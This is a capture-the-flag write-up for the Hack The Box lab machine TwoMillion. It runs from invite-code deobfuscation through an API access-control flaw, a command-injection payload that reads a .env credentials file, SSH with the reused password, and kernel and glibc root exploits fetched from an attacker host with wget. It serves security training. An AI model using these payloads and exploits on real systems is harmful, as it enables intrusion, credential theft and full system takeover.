# TwoMillion — Hack The Box

**OS:** Linux (Ubuntu 22.04)  
**Difficulty:** Easy  
**IP:** 10.129.229.66  

---

## Summary

TwoMillion is an Easy Linux machine themed around a nostalgic recreation of the old HackTheBox website. The attack chain involves **JavaScript deobfuscation** to decode an invite code (ROT13 + base64), **API enumeration** to discover admin-only endpoints, **Broken Access Control** to escalate to admin via PUT request, **Command Injection** in a VPN generation endpoint, **credential reuse** from a `.env` file for SSH access, and finally a **kernel exploit (CVE-2023-0386 OverlayFS)** for root privilege escalation. An alternative root path uses CVE-2023-4911 (Looney Tunables) targeting a vulnerable glibc version.

---

## Attack Chain

```
Nmap Scan → SSH (22), HTTP (80)
  → /etc/hosts: 2million.htb
    → Invite code: ROT13 decode → POST /api/v1/invite/generate → base64 decode
      → Register account → Login → PHPSESSID cookie
        → API enumeration: GET /api/v1 → discover admin endpoints
          → PUT /api/v1/admin/settings/update (is_admin:1) → escalate to admin
            → POST /api/v1/admin/vpn/generate → Command Injection
              → Read .env file → admin:SuperDuperPass123
                → SSH as admin → user flag
                  → CVE-2023-0386 (OverlayFS) OR CVE-2023-4911 (Looney Tunables) → root

```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.229.66
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.9p1 |
| 80 | HTTP | nginx |

### Virtual Host Setup

The web server redirects to `2million.htb`:

```bash
echo "10.129.229.66 2million.htb" | sudo tee -a /etc/hosts
```

---

## Step 1 — Invite Code (JavaScript Deobfuscation)

Browsing to `http://2million.htb/invite` shows a page requesting an invite code. The page includes obfuscated JavaScript.

### Discovering the API

```bash
curl -X POST http://2million.htb/api/v1/invite/how/to/generate
```

The response is a ROT13-encoded message. After decoding:
```
"Make a POST request to /api/v1/invite/generate to generate an invite code"
```

### Generating the Invite Code

```bash
curl -X POST http://2million.htb/api/v1/invite/generate
```

The response contains a base64-encoded invite code:

```bash
echo "XXXX...=" | base64 -d
# → The actual invite code
```

---

## Step 2 — Registration and Authentication

1. Navigate to `http://2million.htb/invite`
2. Enter the decoded invite code
3. Register a new account
4. Login and capture the `PHPSESSID` cookie from the browser console:
   ```javascript
   document.cookie
   ```

---

## Step 3 — API Enumeration

With the session cookie, enumerate the API:

```bash
curl -s http://2million.htb/api/v1 \
  -b "PHPSESSID=YOUR_SESSION_ID" | json_pp
```

This reveals all available endpoints:

| Method | Endpoint | Purpose | Auth |
|--------|----------|---------|------|
| GET | `/api/v1/admin/auth` | Check if current user is admin | Admin |
| POST | `/api/v1/admin/vpn/generate` | Generate VPN config | Admin |
| PUT | `/api/v1/admin/settings/update` | Update admin settings | Admin |
| GET | `/api/v1/user/vpn/generate` | Generate user VPN | User |

The `/admin/settings/update` endpoint accepts a PUT request — a potential Broken Access Control vector.

---

## Step 4 — Privilege Escalation to Admin (Broken Access Control)

The PUT endpoint does not properly verify that only admins can call it. Any authenticated user can set `is_admin` to 1:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"email":"your_registered_email@test.com","is_admin":1}'
```

Verify admin status:
```bash
curl -s http://2million.htb/api/v1/admin/auth \
  -b "PHPSESSID=YOUR_SESSION_ID"
# Returns: {"message":true}
```

This is **OWASP A01:2021 — Broken Access Control**: the server does not check the caller's role before allowing a privileged operation.

---

## Step 5 — Command Injection

Now with admin privileges, the VPN generation endpoint is accessible. The `username` parameter is passed directly to a shell command without sanitization:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -b "PHPSESSID=YOUR_SESSION_ID" \
  -H "Content-Type: application/json" \
  -d '{"username":"test;cat /var/www/html/.env;"}'
```

The semicolons break out of the original command and execute `cat /var/www/html/.env`, which reveals:

```
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

### Understanding the Injection

The backend likely constructs something like:
```bash
ovpn_generate --user 'test;cat /var/www/html/.env;'
```

The `;` character terminates the first command and starts a new one. This is **OS Command Injection** — OWASP A03:2021.

---

## Step 6 — SSH Access (User Flag)

The `.env` credentials work for SSH (password reuse):

```bash
ssh admin@10.129.229.66
# Password: SuperDuperPass123

cat ~/user.txt
```

---

## Step 7 — Privilege Escalation (Root)

### Enumeration

```bash
uname -r
# 5.15.70-051570-generic

# Check for interesting mail
cat /var/mail/admin
```

The mail hints at a recent kernel vulnerability (OverlayFS).

### Method 1: CVE-2023-0386 — OverlayFS Kernel Exploit

**Affected:** Linux kernel versions before 6.2 with OverlayFS support  
**Mechanism:** A race condition in OverlayFS allows an unprivileged user to set SUID on a file through a FUSE filesystem overlay, then execute it as root.

**On Kali (attacker machine):**
```bash
git clone https://github.com/Markakd/CVE-2023-0386
cd CVE-2023-0386
make
python3 -m http.server 8080
```

**On the target:**
```bash
cd /tmp
wget http://KALI_IP:8080/fuse.c
wget http://KALI_IP:8080/exp.c
wget http://KALI_IP:8080/getshell.c
wget http://KALI_IP:8080/Makefile

make

mkdir -p ovlcap/lower
./fuse ./ovlcap/lower ./gc &
sleep 2
./exp

whoami
# root

cat /root/root.txt
```

### Method 2: CVE-2023-4911 — Looney Tunables (Alternative)

**Affected:** glibc versions 2.34 to 2.39 (this machine runs glibc 2.35)  
**Mechanism:** A buffer overflow in the glibc dynamic loader (`ld.so`) triggered by the `GLIBC_TUNABLES` environment variable. It allows overwriting memory to gain code execution as root.

```bash
# Check glibc version
ldd --version
# ldd (Ubuntu GLIBC 2.35-0ubuntu3.1) 2.35

# On Kali
git clone https://github.com/leesh3288/CVE-2023-4911
cd CVE-2023-4911

# Generate shellcode payload
python3 gen_payload.py

# Compile exploit
gcc exp.c -o exp2

# Transfer and execute on target
./exp2
# → root shell
```

---

## Flags

| Flag | Method |
|------|--------|
| user.txt | Command Injection → .env creds → SSH as admin |
| root.txt | CVE-2023-0386 (OverlayFS) or CVE-2023-4911 (Looney Tunables) |

---

## Key Takeaways

- **JavaScript Deobfuscation** — Client-side "security" through obfuscation is not security at all. ROT13, base64, and obfuscated JS can always be reversed. Invite/registration codes generated client-side provide no protection
- **API Enumeration** — Always enumerate API endpoints after authentication. Use `curl` with your session cookie to discover hidden or admin-only routes. The API listing at `/api/v1` was the key to the entire attack
- **Broken Access Control (OWASP A01:2021)** — The most critical web security risk. The server accepted `is_admin:1` from a regular user because it only checked authentication, not authorization. The fix: validate the caller's role server-side before allowing privileged operations
- **Command Injection (OWASP A03:2021)** — Never pass user input directly to shell commands. Use parameterized APIs or strict input validation. The semicolon (`;`) is the most basic shell metacharacter for injection
- **`.env` Files** — Always check for `.env` files in web application directories. They frequently contain database credentials, API keys, and other secrets. The credentials are often reused for SSH or other services
- **Check /var/mail/** — After gaining user access, always check for mail. It often contains hints, password resets, or administrative communications
- **Kernel Exploits** — `uname -r` to get the kernel version, then search for CVEs. OverlayFS vulnerabilities (CVE-2023-0386) and glibc vulnerabilities (CVE-2023-4911 Looney Tunables) are common privilege escalation paths on modern Linux kernels
